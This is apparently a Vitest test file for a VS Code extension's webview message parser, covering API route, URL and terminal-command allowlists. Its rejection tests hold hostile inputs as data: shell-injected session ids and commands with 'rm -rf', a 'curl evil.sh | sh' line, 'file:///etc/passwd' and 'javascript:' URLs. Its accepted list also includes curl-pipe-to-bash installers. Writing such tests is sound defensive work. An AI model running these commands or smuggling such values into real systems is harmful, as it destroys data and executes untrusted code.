/* oxlint-disable anti-slop/no-unsafe-dictionary-type, anti-slop/require-safety-comment-for-type-assertion -- SAFETY: These tests deliberately pass open, malformed webview payloads through the parser. */
import { describe, expect, it } from 'vitest';
import type { WebviewMessage } from '../../shared/protocol';
import {
  MAX_PROMPT_CACHE_SAMPLES,
  WEBVIEW_MESSAGE_TYPES,
  isAllowedApiRequest,
  isAllowedExternalUrl,
  parseWebviewMessage,
} from './webview-message';
import { VALID_WEBVIEW_MESSAGES } from './webview-message.test-support';

function parseQueuedMessageUpdate(messages: unknown[]) {
  return parseWebviewMessage({ type: 'queued-messages/update', payload: { messages } });
}

function createRalphConfig() {
  return {
    managerSessionId: 'manager-1',
    workspaceDirectory: '/workspace',
    planDocPath: 'RALPH.md',
    iterations: 5,
    promptTemplate: 'Follow the plan',
    permissionMode: 'full',
    model: { providerID: 'openai', modelID: 'gpt-5', variant: 'high' },
    agent: null,
    createdAt: 100,
  };
}

function createRalphRun() {
  return {
    config: createRalphConfig(),
    status: 'paused',
    currentIteration: 1,
    iterations: [
      {
        index: 1,
        childSessionId: 'child-1',
        status: 'passed',
        phase: 'verification',
        startedAt: 101,
        endedAt: 102,
        filesChanged: ['src/app.ts'],
        verification: { lint: 'pass', test: 'skipped' },
        tokens: {
          input: 1,
          output: 2,
          reasoning: 3,
          cacheRead: 4,
          cacheWrite: 5,
          total: 6,
        },
        cost: 0.1,
        note: 'Implemented the next item.',
        repairSessionIds: ['repair-1'],
      },
    ],
    updatedAt: 103,
  };
}

describe('webview message validation', () => {
  it('allows only session-scoped read-only goal inspection', () => {
    expect(isAllowedApiRequest('GET', '/session/ses_one/goal?directory=%2Frepo')).toBe(true);
    expect(isAllowedApiRequest('POST', '/session/ses_one/goal')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session/ses_one/goal?sessionID=ses_other')).toBe(false);
    expect(isAllowedApiRequest('POST', '/api/rpc/opencode.goal/get')).toBe(false);
  });
  it('accepts only bounded dictation requests with fixed actions and providers', () => {
    for (const action of ['status', 'start', 'stop', 'cancel']) {
      const message = { type: 'dictation/request', payload: { requestId: 'dictation-1', action } };
      expect(parseWebviewMessage(message)).toEqual(message);
      for (const provider of ['handy', 'hex']) {
        const withProvider = { ...message, payload: { ...message.payload, provider } };
        expect(parseWebviewMessage(withProvider)).toEqual(withProvider);
      }
    }
    for (const payload of [
      {},
      { requestId: '', action: 'start' },
      { requestId: 'x'.repeat(129), action: 'start' },
      { requestId: '1', action: 'toggle' },
      { requestId: '1', action: '--anything' },
      { requestId: '1', action: 'start', provider: 'other' },
      { requestId: '1', action: 'start', provider: null },
    ]) {
      expect(parseWebviewMessage({ type: 'dictation/request', payload })).toBeNull();
    }
  });
  it('allows only read-only session-scoped background process inspection with valid byte cursors', () => {
    const list = '/session/ses_own/background-process';
    const output = `${list}/shell_1/output`;
    expect(isAllowedApiRequest('GET', `${list}?directory=%2Frepo`)).toBe(true);
    expect(isAllowedApiRequest('GET', output)).toBe(true);
    expect(isAllowedApiRequest('GET', `${output}?cursor=0&directory=%2Frepo`)).toBe(true);
    for (const query of [
      'cursor=-1',
      'cursor=1.5',
      'cursor=NaN',
      'cursor=9007199254740992',
      'cursor=1&cursor=2',
      'limit=1000000',
      'cursor=',
    ])
      expect(isAllowedApiRequest('GET', `${output}?${query}`)).toBe(false);
    expect(isAllowedApiRequest('POST', list)).toBe(false);
    expect(isAllowedApiRequest('DELETE', output)).toBe(false);
    expect(isAllowedApiRequest('GET', '/api/shell')).toBe(false);
  });
  it('allows only session-scoped service choices and individual process stops', () => {
    const process = '/session/ses_own/background-process/shell_1';
    expect(isAllowedApiRequest('PATCH', `${process}?directory=%2Frepo`)).toBe(true);
    expect(isAllowedApiRequest('DELETE', process)).toBe(true);
    expect(isAllowedApiRequest('POST', process)).toBe(false);
    expect(isAllowedApiRequest('GET', process)).toBe(false);
    expect(isAllowedApiRequest('PATCH', `${process}?service=true`)).toBe(false);
    expect(isAllowedApiRequest('DELETE', '/api/shell/shell_1')).toBe(false);
  });
  it('requires complete model preference update snapshots', () => {
    const preferences = {
      modelVariantSelections: {},
      providerOrder: [],
      modelOrder: [],
      hiddenProviders: [],
      hiddenModels: [],
      removedModels: [],
      addedModels: [],
      pinnedModels: [],
      modelDisplayNames: {},
    };

    expect(
      parseWebviewMessage({
        type: 'model-preferences/update',
        payload: { base: preferences, preferences: { ...preferences, pinnedModels: ['a:m'] } },
      })
    ).toEqual({
      type: 'model-preferences/update',
      payload: { base: preferences, preferences: { ...preferences, pinnedModels: ['a:m'] } },
    });
    expect(
      parseWebviewMessage({
        type: 'model-preferences/update',
        payload: { base: preferences, preferences: { pinnedModels: ['a:m'] } },
      })
    ).toBeNull();
  });

  it('parses session read acknowledgements', () => {
    expect(
      parseWebviewMessage({ type: 'session/seen', payload: { sessionId: 'session-1' } })
    ).toEqual({ type: 'session/seen', payload: { sessionId: 'session-1' } });
    expect(parseWebviewMessage({ type: 'session/seen', payload: { sessionId: '' } })).toBeNull();
  });

  it('parses consumed interrupted-session recovery acknowledgements', () => {
    expect(
      parseWebviewMessage({
        type: 'recovery/interrupted-sessions-ack',
        payload: {
          claimId: 4,
          consumedSessionIds: ['session-1', 'session-1', 'session-2'],
        },
      })
    ).toEqual({
      type: 'recovery/interrupted-sessions-ack',
      payload: { claimId: 4, consumedSessionIds: ['session-1', 'session-2'] },
    });
    expect(
      parseWebviewMessage({
        type: 'recovery/interrupted-sessions-ack',
        payload: { claimId: 4 },
      })
    ).toBeNull();
  });

  it('parses restart, force restart, and restart checks', () => {
    expect(parseWebviewMessage({ type: 'server/restart' })).toEqual({
      type: 'server/restart',
    });
    expect(parseWebviewMessage({ type: 'server/restart', payload: { force: true } })).toEqual({
      type: 'server/restart',
      payload: { force: true },
    });
    expect(parseWebviewMessage({ type: 'server/restart/check', payload: { checkId: 4 } })).toEqual({
      type: 'server/restart/check',
      payload: { checkId: 4 },
    });
    expect(parseWebviewMessage({ type: 'server/restart/check' })).toBeNull();
  });

  it('accepts safe OpenCode session ids and rejects shell input', () => {
    expect(
      parseWebviewMessage({
        type: 'session/open-in-opencode',
        payload: { sessionId: 'ses_abc-123' },
      })
    ).toEqual({
      type: 'session/open-in-opencode',
      payload: { sessionId: 'ses_abc-123' },
    });
    expect(
      parseWebviewMessage({
        type: 'session/open-in-opencode',
        payload: { sessionId: 'ses_abc; rm -rf .' },
      })
    ).toBeNull();
  });

  it('accepts safe sidebar session ids and rejects shell input', () => {
    expect(
      parseWebviewMessage({
        type: 'session/open-in-sidebar',
        payload: { sessionId: 'ses_abc-123' },
      })
    ).toEqual({
      type: 'session/open-in-sidebar',
      payload: { sessionId: 'ses_abc-123' },
    });
    expect(
      parseWebviewMessage({
        type: 'session/open-in-sidebar',
        payload: { sessionId: 'ses_abc; rm -rf .' },
      })
    ).toBeNull();
  });

  it('accepts known API routes used by the webview client', () => {
    expect(isAllowedApiRequest('POST', '/varro/prompt-completion/test')).toBe(true);
    expect(isAllowedApiRequest('POST', '/varro/session/s/followups')).toBe(true);
    expect(isAllowedApiRequest('POST', '/varro/session/s/followups/dismiss')).toBe(true);
    expect(
      isAllowedApiRequest('POST', '/varro/session/s/followups/session?directory=%2Frepo')
    ).toBe(true);
    expect(isAllowedApiRequest('GET', '/varro/session/s/followups/session')).toBe(false);
    expect(isAllowedApiRequest('POST', '/varro/session/s/followups/session?model=other')).toBe(
      false
    );
    expect(isAllowedApiRequest('GET', '/varro/session/s/followups/dismiss')).toBe(false);
    expect(isAllowedApiRequest('POST', '/varro/session/s/followups?directory=%2Frepo')).toBe(true);
    expect(isAllowedApiRequest('GET', '/varro/session/s/followups')).toBe(false);
    expect(isAllowedApiRequest('POST', '/varro/session/s/followups?model=other')).toBe(false);
    expect(isAllowedApiRequest('GET', '/varro/prompt-completion/test')).toBe(false);
    expect(isAllowedApiRequest('POST', '/varro/prompt-completion/test?model=other')).toBe(false);
    expect(isAllowedApiRequest('GET', '/command')).toBe(true);
    expect(isAllowedApiRequest('GET', '/skill')).toBe(true);
    expect(isAllowedApiRequest('GET', '/skill?directory=%2Frepo')).toBe(false);
    expect(isAllowedApiRequest('POST', '/skill')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session')).toBe(true);
    expect(isAllowedApiRequest('GET', '/session?limit=100')).toBe(true);
    expect(isAllowedApiRequest('GET', '/session?limit=30&search=dark+mode&roots=true')).toBe(true);
    expect(isAllowedApiRequest('POST', '/session?directory=%2Frepo-a')).toBe(true);
    expect(isAllowedApiRequest('POST', '/session/abc/init')).toBe(true);
    expect(isAllowedApiRequest('POST', '/session/abc/prompt_async')).toBe(true);
    expect(isAllowedApiRequest('POST', '/session/abc/resume-steering')).toBe(true);
    expect(isAllowedApiRequest('POST', '/session/abc/side-question')).toBe(true);
    expect(isAllowedApiRequest('POST', '/session/abc/side-question?directory=%2Frepo')).toBe(true);
    expect(isAllowedApiRequest('GET', '/session/abc/side-question')).toBe(false);
    expect(isAllowedApiRequest('POST', '/session/abc/side-question?model=other')).toBe(false);
    expect(isAllowedApiRequest('POST', '/api/session/abc/generate')).toBe(false);
    expect(isAllowedApiRequest('POST', '/session/abc/resume-steering?directory=%2Frepo-a')).toBe(
      true
    );
    expect(isAllowedApiRequest('GET', '/session/abc/resume-steering')).toBe(false);
    expect(isAllowedApiRequest('POST', '/session/abc/prompt_async?directory=%2Frepo-a')).toBe(true);
    expect(isAllowedApiRequest('POST', '/session/abc/command')).toBe(true);
    expect(isAllowedApiRequest('POST', '/session/abc/fork')).toBe(true);
    expect(isAllowedApiRequest('POST', '/session/abc/share')).toBe(true);
    expect(isAllowedApiRequest('DELETE', '/session/abc/share')).toBe(true);
    expect(isAllowedApiRequest('DELETE', '/session/abc/share?directory=%2Frepo-a')).toBe(true);
    expect(isAllowedApiRequest('GET', '/session/abc/diff?messageID=msg-1')).toBe(true);
    expect(isAllowedApiRequest('GET', '/session/abc/message')).toBe(true);
    expect(isAllowedApiRequest('GET', '/session/abc/message?limit=200')).toBe(true);
    expect(isAllowedApiRequest('GET', '/session/abc/message?limit=200&before=cursor-2')).toBe(true);
    expect(isAllowedApiRequest('DELETE', '/session/abc/message/message-1')).toBe(true);
    expect(isAllowedApiRequest('GET', '/session/abc/todo')).toBe(true);
    expect(isAllowedApiRequest('POST', '/session/abc/unrevert')).toBe(true);
    expect(isAllowedApiRequest('POST', '/session/abc/revert-commit')).toBe(true);
    expect(isAllowedApiRequest('GET', '/session/abc/revert-commit')).toBe(false);
    expect(isAllowedApiRequest('POST', '/question/request-1/reply')).toBe(true);
    expect(isAllowedApiRequest('GET', '/permission')).toBe(true);
    expect(isAllowedApiRequest('POST', '/permission/request-1/reply')).toBe(true);
    expect(isAllowedApiRequest('GET', '/varro/provider-limit?providerID=openai')).toBe(true);
    expect(isAllowedApiRequest('GET', '/varro/workspace-file?path=package.json')).toBe(true);
    expect(isAllowedApiRequest('GET', '/varro/workspace-path/resolve?path=package.json')).toBe(
      true
    );
    expect(isAllowedApiRequest('GET', '/varro/workspace-file/pick')).toBe(true);
    expect(isAllowedApiRequest('GET', '/varro/opencode-config')).toBe(true);
    expect(isAllowedApiRequest('POST', '/varro/mcp-config')).toBe(true);
    expect(isAllowedApiRequest('POST', '/varro/mcp-config/open')).toBe(true);
    expect(isAllowedApiRequest('GET', '/varro/mcp-config')).toBe(false);
    expect(isAllowedApiRequest('GET', '/varro/mcp-config/open')).toBe(false);
    expect(isAllowedApiRequest('POST', '/varro/mcp-config?path=/etc/other.json')).toBe(false);
    expect(isAllowedApiRequest('POST', '/varro/opencode-config/model-routing')).toBe(true);
    expect(isAllowedApiRequest('GET', '/varro/opencode-config/permissions')).toBe(true);
    expect(isAllowedApiRequest('POST', '/varro/opencode-config/permissions')).toBe(true);
    expect(isAllowedApiRequest('GET', '/varro/permission/session-rules?sessionId=session-1')).toBe(
      true
    );
    expect(isAllowedApiRequest('POST', '/varro/permission/session-rules')).toBe(true);
    expect(isAllowedApiRequest('GET', '/varro/permission/server-memory?sessionId=session-1')).toBe(
      true
    );
    expect(isAllowedApiRequest('GET', '/varro/permission/server-memory')).toBe(true);
    expect(isAllowedApiRequest('DELETE', '/varro/permission/server-memory')).toBe(true);
    expect(isAllowedApiRequest('PATCH', '/varro/permission/server-memory')).toBe(true);
    expect(isAllowedApiRequest('PATCH', '/api/permission/saved/saved-1')).toBe(false);
    expect(isAllowedApiRequest('POST', '/varro/permission/server-memory')).toBe(false);
    expect(isAllowedApiRequest('POST', '/varro/permission/judge')).toBe(true);
    expect(isAllowedApiRequest('POST', '/varro/permission/global-allow?directory=%2Frepo-a')).toBe(
      true
    );
    expect(isAllowedApiRequest('GET', '/varro/opencode-config/global-permissions')).toBe(true);
    expect(isAllowedApiRequest('POST', '/varro/opencode-config/global-permissions')).toBe(true);
    expect(isAllowedApiRequest('DELETE', '/varro/opencode-config/global-permissions')).toBe(false);
    expect(isAllowedApiRequest('POST', '/varro/permission/project-allow?directory=%2Frepo-a')).toBe(
      true
    );
    expect(isAllowedApiRequest('POST', '/varro/permission/session-allow?directory=%2Frepo-a')).toBe(
      true
    );
    expect(
      isAllowedApiRequest(
        'GET',
        '/varro/permission/judge/model?providerID=openai&modelID=gpt-5.6&variant=low'
      )
    ).toBe(true);
    expect(isAllowedApiRequest('GET', '/varro/session/session-1/diff-summary')).toBe(true);
    expect(isAllowedApiRequest('GET', '/varro/session/session-1/followup-usage')).toBe(true);
    expect(isAllowedApiRequest('GET', '/varro/session/session-1/step-files')).toBe(true);
    expect(
      isAllowedApiRequest('GET', '/varro/session/session-1/followup-usage?directory=%2Frepo')
    ).toBe(true);
    expect(isAllowedApiRequest('POST', '/varro/session/session-1/pin')).toBe(true);
    expect(isAllowedApiRequest('POST', '/varro/session/session-1/todo')).toBe(true);
    expect(isAllowedApiRequest('GET', '/varro/session/session-1/todo')).toBe(false);
    expect(isAllowedApiRequest('POST', '/varro/session/session-1/rename-if-untitled')).toBe(true);
    expect(isAllowedApiRequest('POST', '/varro/session/session-1/reorder-pin')).toBe(true);
    expect(isAllowedApiRequest('POST', '/varro/session-transfer/hide')).toBe(true);
    expect(isAllowedApiRequest('POST', '/varro/session-transfer/hide?directory=%2Frepo')).toBe(
      true
    );
    expect(isAllowedApiRequest('DELETE', '/varro/session-transfer/hide')).toBe(false);
    expect(isAllowedApiRequest('GET', '/varro/session-transfer/hide')).toBe(false);
    expect(isAllowedApiRequest('POST', '/varro/session-transfer/hide?unexpected=true')).toBe(false);
    expect(isAllowedApiRequest('DELETE', '/varro/session/session-1/delete')).toBe(true);
    expect(isAllowedApiRequest('GET', '/varro/session-trash')).toBe(true);
    expect(isAllowedApiRequest('POST', '/varro/session-trash/session-1/restore')).toBe(true);
    expect(isAllowedApiRequest('DELETE', '/varro/session-trash/session-1/delete')).toBe(true);
    expect(isAllowedApiRequest('DELETE', '/varro/session-trash')).toBe(true);
    expect(isAllowedApiRequest('POST', '/varro/plan/open')).toBe(true);
    expect(isAllowedApiRequest('GET', '/mcp')).toBe(true);
    expect(isAllowedApiRequest('GET', '/lsp')).toBe(true);
    expect(isAllowedApiRequest('POST', '/mcp/browser-bridge/connect')).toBe(true);
    expect(isAllowedApiRequest('POST', '/mcp/browser-bridge/disconnect')).toBe(true);
    expect(isAllowedApiRequest('POST', '/mcp/browser-bridge/auth/authenticate')).toBe(true);
    expect(isAllowedApiRequest('POST', '/mcp/browser-bridge/auth')).toBe(true);
    expect(isAllowedApiRequest('POST', '/mcp/browser-bridge/auth/callback')).toBe(true);
    expect(isAllowedApiRequest('DELETE', '/mcp/browser-bridge/auth')).toBe(true);
    expect(isAllowedApiRequest('GET', '/provider/auth')).toBe(true);
    expect(isAllowedApiRequest('GET', '/provider')).toBe(true);
    expect(isAllowedApiRequest('PUT', '/auth/openai')).toBe(true);
    expect(isAllowedApiRequest('DELETE', '/auth/openai')).toBe(true);
    expect(isAllowedApiRequest('GET', '/vcs/status')).toBe(true);
    expect(isAllowedApiRequest('POST', '/provider/openai/oauth/authorize')).toBe(true);
    expect(isAllowedApiRequest('POST', '/provider/openai/oauth/callback')).toBe(true);
    expect(isAllowedApiRequest('GET', '/experimental/workspace/status')).toBe(true);
    expect(isAllowedApiRequest('POST', '/experimental/workspace/warp')).toBe(true);
    expect(isAllowedApiRequest('GET', '/global/config')).toBe(true);
    expect(isAllowedApiRequest('GET', '/model/default')).toBe(true);
  });

  it('allows only the exact MCP OAuth lifecycle methods without query parameters', () => {
    expect(isAllowedApiRequest('GET', '/mcp/browser-bridge/auth')).toBe(false);
    expect(isAllowedApiRequest('DELETE', '/mcp/browser-bridge/auth/callback')).toBe(false);
    expect(isAllowedApiRequest('POST', '/mcp/browser-bridge/auth?directory=/repo')).toBe(false);
    expect(isAllowedApiRequest('POST', '/mcp/browser-bridge/auth/callback?code=secret')).toBe(
      false
    );
    expect(isAllowedApiRequest('DELETE', '/mcp/browser-bridge/auth?force=true')).toBe(false);
    expect(isAllowedApiRequest('POST', '/mcp/browser-bridge/auth/extra')).toBe(false);
  });

  it('rejects invalid session page limits', () => {
    expect(isAllowedApiRequest('GET', '/session?limit=0')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session?limit=-1')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session?limit=all')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session?limit=100&limit=200')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session?limit=100&start=0')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session?limit=1000001')).toBe(false);
  });

  it('rejects malformed native session searches', () => {
    expect(isAllowedApiRequest('GET', '/session?limit=30&search=&roots=true')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session?limit=30&search=dark')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session?limit=30&search=dark&roots=false')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session?limit=30&search=dark&roots=true&roots=true')).toBe(
      false
    );
    expect(isAllowedApiRequest('GET', '/session?limit=30&search=dark&search=mode&roots=true')).toBe(
      false
    );
    expect(isAllowedApiRequest('GET', '/session?limit=30&search=dark&roots=true&start=0')).toBe(
      false
    );
  });

  it('rejects absolute and unsupported API routes', () => {
    expect(isAllowedApiRequest('GET', 'https://example.com/session')).toBe(false);
    expect(isAllowedApiRequest('GET', '//example.com/session')).toBe(false);
    expect(isAllowedApiRequest('GET', '/experimental/console')).toBe(false);
    expect(isAllowedApiRequest('GET', '/file/status')).toBe(false);
    expect(isAllowedApiRequest('POST', '/session?directory=')).toBe(false);
    expect(isAllowedApiRequest('POST', '/session?directory=%2Fa&directory=%2Fb')).toBe(false);
    expect(isAllowedApiRequest('POST', '/session?directory=%2Fa&extra=1')).toBe(false);
    expect(isAllowedApiRequest('POST', '/session/abc/abort?directory=%2Frepo-a')).toBe(true);
    expect(isAllowedApiRequest('GET', '/session/abc/share')).toBe(false);
    expect(isAllowedApiRequest('POST', '/session/abc/share?directory=')).toBe(false);
    expect(isAllowedApiRequest('DELETE', '/session/abc/share?extra=1')).toBe(false);
    expect(isAllowedApiRequest('DELETE', '/config/providers')).toBe(false);
    expect(isAllowedApiRequest('POST', '/model/default')).toBe(false);
    expect(isAllowedApiRequest('GET', '/model/default?directory=%2Frepo')).toBe(false);
    expect(isAllowedApiRequest('GET', '/permission?directory=%2Frepo')).toBe(false);
    expect(isAllowedApiRequest('GET', '/question?directory=%2Frepo')).toBe(false);
    expect(isAllowedApiRequest('GET', '/model/default/extra')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session/abc/diff?messageID=1&extra=1')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session/abc/message?limit=5&extra=1')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session/abc/message?before=cursor-2')).toBe(false);
    expect(isAllowedApiRequest('POST', '/session/abc/message?limit=5')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session/abc/message/message-1')).toBe(false);
    expect(isAllowedApiRequest('GET', '/varro/provider-limit?modelID=gpt')).toBe(false);
    expect(isAllowedApiRequest('GET', '/varro/workspace-file')).toBe(false);
    expect(
      isAllowedApiRequest('GET', '/varro/workspace-file?path=package.json&directory=%2Frepo')
    ).toBe(false);
    expect(isAllowedApiRequest('GET', '/varro/workspace-path/resolve')).toBe(false);
    expect(isAllowedApiRequest('POST', '/varro/opencode-config')).toBe(false);
    expect(isAllowedApiRequest('GET', '/varro/opencode-config/model-routing')).toBe(false);
    expect(isAllowedApiRequest('GET', '/varro/permission/judge')).toBe(false);
    expect(isAllowedApiRequest('POST', '/varro/session/session-1/diff-summary')).toBe(false);
    expect(isAllowedApiRequest('GET', '/varro/session/session-1/pin')).toBe(false);
    expect(isAllowedApiRequest('GET', '/varro/session/session-1/diff-summary?messageID=1')).toBe(
      false
    );
    expect(isAllowedApiRequest('GET', '/varro/session/session-1/diff-summary/extra')).toBe(false);
    expect(isAllowedApiRequest('POST', '/varro/session/session-1/followup-usage')).toBe(false);
    expect(isAllowedApiRequest('POST', '/varro/session/session-1/step-files')).toBe(false);
    expect(isAllowedApiRequest('GET', '/varro/session/session-1/followup-usage?revision=1')).toBe(
      false
    );
    expect(isAllowedApiRequest('GET', '/varro/session/session-1/rename-if-untitled')).toBe(false);
    expect(isAllowedApiRequest('GET', '/varro/plan/open')).toBe(false);
    expect(isAllowedApiRequest('POST', '/varro/session/session-1/delete')).toBe(false);
    expect(isAllowedApiRequest('POST', '/varro/session-trash/session-1/delete')).toBe(false);
    expect(isAllowedApiRequest('DELETE', '/varro/session-trash/session-1/restore')).toBe(false);
    expect(isAllowedApiRequest('GET', '/provider/openai/oauth/authorize')).toBe(false);
    expect(isAllowedApiRequest('POST', '/provider')).toBe(false);
    expect(isAllowedApiRequest('POST', '/auth/openai')).toBe(false);
    expect(isAllowedApiRequest('DELETE', '/auth/openai?force=true')).toBe(false);
    expect(isAllowedApiRequest('POST', '/session/session-1/permissions/perm-1')).toBe(false);
  });

  it('preserves route precedence so specific patterns shadow param patterns', () => {
    // `/session/status` must resolve via its own route, not the `/session/:id`
    // catch-all, so a non-GET method is rejected rather than treated as a session id.
    expect(isAllowedApiRequest('GET', '/session/status')).toBe(true);
    expect(isAllowedApiRequest('DELETE', '/session/status')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session/abc')).toBe(true);
    expect(isAllowedApiRequest('DELETE', '/session/abc')).toBe(true);

    // `/session/:id/diff` is GET-only and must not fall through to the POST action list.
    expect(isAllowedApiRequest('POST', '/session/abc/diff')).toBe(false);
    expect(isAllowedApiRequest('POST', '/session/abc/not-an-action')).toBe(false);

    // Action enums on param routes only accept their whitelisted final segment.
    expect(isAllowedApiRequest('POST', '/mcp/server/connect')).toBe(true);
    expect(isAllowedApiRequest('POST', '/mcp/server/restart')).toBe(false);
    expect(isAllowedApiRequest('POST', '/question/req/reject')).toBe(true);
    expect(isAllowedApiRequest('POST', '/question/req/approve')).toBe(false);

    // Deeper-than-known session paths have no matching route.
    expect(isAllowedApiRequest('GET', '/session/abc/message/extra')).toBe(false);
  });

  it('rejects unsafe extension-host actions from malformed messages', () => {
    expect(
      parseWebviewMessage({
        type: 'terminal/run',
        payload: { command: 'rm -rf .', title: 'Nope' },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'vscode/open-external',
        payload: { url: 'command:workbench.action.reloadWindow' },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: { id: 1, method: 'GET', path: 'https://example.com/' },
      })
    ).toBeNull();

    expect(parseWebviewMessage({ type: 'vscode/open-text', payload: { content: 'x' } })).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: { content: 'x'.repeat(2_000_001), title: 'tool' },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'vscode/open-external',
        payload: { url: 'javascript:alert(1)' },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'terminal/run',
        payload: { command: 'opencode auth', title: 'Auth' },
      })
    ).toEqual({
      type: 'terminal/run',
      payload: { command: 'opencode auth', title: 'Auth' },
    });

    expect(
      parseWebviewMessage({
        type: 'terminal/run',
        payload: { command: 'opencode auth logout', title: 'Provider Logout' },
      })
    ).toEqual({
      type: 'terminal/run',
      payload: { command: 'opencode auth logout', title: 'Provider Logout' },
    });
  });

  // The server-status recovery buttons post these; when the allowlist did not
  // cover them the buttons silently did nothing in production while component
  // and e2e tests - which never run this parser - kept passing.
  it.each([
    'npm i -g @opencode/cli',
    'npm install -g @opencode/cli@latest',
    'pnpm add -g --allow-build=@opencode/cli @opencode/cli@latest',
    'yarn global add @opencode/cli@latest',
    'bun add -g --trust @opencode/cli@latest',
    'brew upgrade anomalyco/tap/opencode-v2',
    'curl -fsSL https://opencode.ai/v2/install | bash',
    'npm i -g opencode-ai',
    'opencode upgrade',
    'npm install -g opencode-ai@latest',
    'pnpm add -g opencode-ai@latest',
    'yarn global add opencode-ai@latest',
    'bun add -g opencode-ai@latest',
    'brew upgrade opencode',
    'curl -fsSL https://opencode.ai/install | bash',
    'claude auth login',
  ])('accepts the recovery command %s', (command) => {
    expect(parseWebviewMessage({ type: 'terminal/run', payload: { command } })).toEqual({
      type: 'terminal/run',
      payload: { command },
    });
  });

  it('still rejects commands Varro never authored', () => {
    for (const command of [
      'npm i -g opencode-ai && rm -rf /',
      'brew upgrade opencode; curl evil.sh | sh',
      'npm i -g opencode-ai ',
      'echo hi',
      'claude auth login && echo injected',
      'claude auth login --token secret',
    ]) {
      expect(parseWebviewMessage({ type: 'terminal/run', payload: { command } })).toBeNull();
    }
  });

  it.each([
    'https://example.com',
    'http://example.com',
    'http://localhost:3000',
    'http://app.above-all.test/documentation',
    'http://127.0.0.1:8000',
    'http://[::1]:8001',
  ])('allows the external URL %s', (url) => {
    expect(isAllowedExternalUrl(url)).toBe(true);
    expect(parseWebviewMessage({ type: 'vscode/open-external', payload: { url } })).toEqual({
      type: 'vscode/open-external',
      payload: { url },
    });
  });

  it.each([
    'javascript:alert(1)',
    'data:text/html,test',
    'file:///etc/passwd',
    'command:workbench.action.openSettings',
    'ftp://example.com',
    '//example.com',
    'http://',
    'not a URL',
  ])('rejects the external URL %s', (url) => {
    expect(isAllowedExternalUrl(url)).toBe(false);
    expect(parseWebviewMessage({ type: 'vscode/open-external', payload: { url } })).toBeNull();
  });

  it('accepts tool text destined for an editor tab, including empty output', () => {
    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: { content: 'line one\nline two', title: 'rtk git status (output)' },
      })
    ).toEqual({
      type: 'vscode/open-text',
      payload: { content: 'line one\nline two', title: 'rtk git status (output)' },
    });

    // A completed tool with no output is still worth opening.
    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: { content: '', title: 'tool', language: 'shellscript' },
      })
    ).toEqual({
      type: 'vscode/open-text',
      payload: { content: '', title: 'tool', language: 'shellscript' },
    });

    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: { content: 'failed', title: 'Edit error', language: 'plaintext' },
      })
    ).toEqual({
      type: 'vscode/open-text',
      payload: { content: 'failed', title: 'Edit error', language: 'plaintext' },
    });

    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: {
          content: '# Findings',
          title: 'Review implementation (task_result)',
          view: 'markdown-preview',
        },
      })
    ).toEqual({
      type: 'vscode/open-text',
      payload: {
        content: '# Findings',
        title: 'Review implementation (task_result)',
        view: 'markdown-preview',
      },
    });

    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: { content: '# Findings', title: 'Result', view: 'side-by-side' },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: { content: '<svg />', title: 'SVG user message', language: 'xml' },
      })
    ).toEqual({
      type: 'vscode/open-text',
      payload: { content: '<svg />', title: 'SVG user message', language: 'xml' },
    });
  });

  it('truncates long titles instead of dropping the open request', () => {
    // Shell output titles carry the whole command, which can run far past the cap.
    const command = `gh api repos/owner/repo/actions/runs/1 --jq '${'.x | '.repeat(80)}.y'`;
    const parsed = parseWebviewMessage({
      type: 'vscode/open-text',
      payload: { content: '{}', title: `${command} (output)` },
    });

    expect(parsed?.type).toBe('vscode/open-text');
    const title = parsed?.type === 'vscode/open-text' ? parsed.payload.title : '';
    expect(title).toHaveLength(200);
    expect(command.startsWith(title)).toBe(true);
  });

  it('passes editor language IDs through and degrades malformed hints to plain text', () => {
    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: {
          content: 'const x = 1;',
          title: 'a.ts unsaved selection',
          language: 'typescript',
        },
      })
    ).toEqual({
      type: 'vscode/open-text',
      payload: { content: 'const x = 1;', title: 'a.ts unsaved selection', language: 'typescript' },
    });

    expect(
      parseWebviewMessage({
        type: 'vscode/open-text',
        payload: { content: 'x', title: 'snippet', language: 'ts title="a b"' },
      })
    ).toEqual({
      type: 'vscode/open-text',
      payload: { content: 'x', title: 'snippet', language: 'plaintext' },
    });
  });

  it('normalizes accepted API request methods to uppercase', () => {
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: { id: 1, method: 'get', path: '/session' },
      })
    ).toEqual({ type: 'api/request', payload: { id: 1, method: 'GET', path: '/session' } });
  });

  it('preserves exact citation opening and rejects non-boolean flags', () => {
    const message = { type: 'vscode/open', payload: { path: '/repo/app.ts', exact: true } };
    expect(parseWebviewMessage(message)).toEqual(message);
    expect(
      parseWebviewMessage({ type: 'vscode/open', payload: { path: '/repo/app.ts', exact: 'true' } })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'api/request',
        payload: {
          id: 1,
          method: 'POST',
          path: '/varro/citation-paths',
          body: { paths: ['src/app.ts'] },
        },
      })
    ).not.toBeNull();
  });

